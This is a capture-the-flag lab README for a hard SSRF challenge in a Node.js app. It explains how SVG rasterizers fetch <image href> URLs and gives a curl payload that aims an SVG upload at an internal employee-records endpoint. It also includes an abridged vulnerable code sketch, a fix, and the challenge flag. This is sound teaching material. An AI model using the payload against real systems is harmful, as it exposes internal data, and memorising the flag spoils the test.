# SSRF via File Parsing (XXE) — Hard

**Category:** 04-ssrf
**Stack:** Node.js / Express
**Difficulty:** Hard — the XML importer is genuinely hardened; the bug is in a different feature entirely

## Real-World Context

SVG is XML. That one fact has consequences most developers never
think about: anywhere an app accepts SVG uploads and generates a
server-side preview or thumbnail (avatars, logos, document previews),
it's running an XML-aware rendering pipeline — and real SVG
rasterizers (librsvg, ImageMagick's SVG delegate, headless-browser-
based renderers) resolve `<image href="...">` references to actually
draw the embedded image, fetching arbitrary URLs to do it. This has
been found as a real, exploitable SSRF vector in multiple production
systems, completely independent of whatever XXE hardening the app's
*other* XML-processing code paths have.

## Objective

The contact importer is properly hardened now — both DOCTYPE and
XInclude are rejected. Find an entirely different feature that still
performs an unrestricted fetch during XML/SVG processing.

Flag: `FLAG{svg_rasterizer_ssrf_error_leak_hard_ok}`

## How to Run

```bash
chmod +x run.sh
./run.sh   # port 12403
```

Visit: `http://localhost:12403`

## Tools to Use

- **Burp Suite** (Repeater) — confirm `/import-contacts` is solid now,
  then explore what other upload features exist
- **curl** — post an SVG body directly

## Hints

1. Confirm both earlier tricks are dead on `/import-contacts`.
2. This app also has an avatar upload feature. SVG files are XML too —
   what happens when the server tries to render one?
3. An `<image href="...">` element inside an SVG is how you embed
   another image. Point it at something that *isn't* an image and see
   what the error message tells you.

## Curl Hints

```bash
curl -s -X POST http://localhost:12403/upload-avatar \
  -H "Content-Type: image/svg+xml" \
  --data-binary '<svg xmlns="http://www.w3.org/2000/svg"><image href="http://localhost:19403/hr/employee-records"/></svg>'
```

## What's Actually Happening (read after solving)

```js
async function rasterizeSvg(svgText) {
  const m = svgText.match(/<image[^>]+(?:href|xlink:href)="([^"]+)"/);
  const r = await fetch(url);                 // 🚨 no restriction at all
  if (!contentType.startsWith('image/')) {
    const body = await r.text();
    return { error: '...', debug_preview: body.slice(0, 500) };  // 🚨 leaks the fetched content
  }
}
```

Two things compound here: the SSRF itself (the rasterizer will fetch
anything), and a debug-friendly error message that happens to echo
back whatever it fetched when that content doesn't look like a real
image — turning what might otherwise be a purely blind SSRF into one
you can read data through directly. Real rasterizer SSRF findings are
often exactly this: an edge-case error path that wasn't designed with
"the input is attacker-controlled and the error could leak internal
data" in mind. The fix: restrict SVG `<image>` references to safe
schemes (data URIs, or same-origin paths only) before the document ever
reaches a rendering library, and make error paths report generic
failures, never fetched content.
